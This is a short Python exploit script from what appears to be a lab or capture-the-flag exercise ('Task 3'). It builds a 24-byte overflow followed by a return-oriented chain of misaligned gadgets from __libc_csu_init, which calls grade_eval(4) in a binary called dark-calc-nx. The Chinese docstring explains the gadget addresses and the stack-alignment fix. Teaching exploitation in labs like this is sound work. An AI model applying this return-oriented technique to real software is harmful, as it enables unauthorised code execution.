#!/usr/bin/env python3
"""Task 3: 在 dark-calc-nx（NX + ASLR + 非 PIE）上用 ROP 调用 grade_eval(4)。

gadget 来自 __libc_csu_init 末尾的 41 5f c3：
    0x401a33: pop rdi; ret   （从 pop r15 的 5f 字节开始错位解码）
    0x401a34: ret
grade_eval 在 0x401978。

链条：padding(24) | pop rdi; ret | 4 | ret | grade_eval
多放一个 ret 是为了把 rsp 再抬高 8 字节，修复 printf 的栈对齐。
"""
import struct
import sys

p64 = lambda x: struct.pack("<Q", x)

POP_RDI = 0x401A33
RET = 0x401A34
GRADE_EVAL = 0x401978

payload = b"A" * 24
payload += p64(POP_RDI) + p64(4) + p64(RET) + p64(GRADE_EVAL)

sys.stdout.buffer.write(payload)
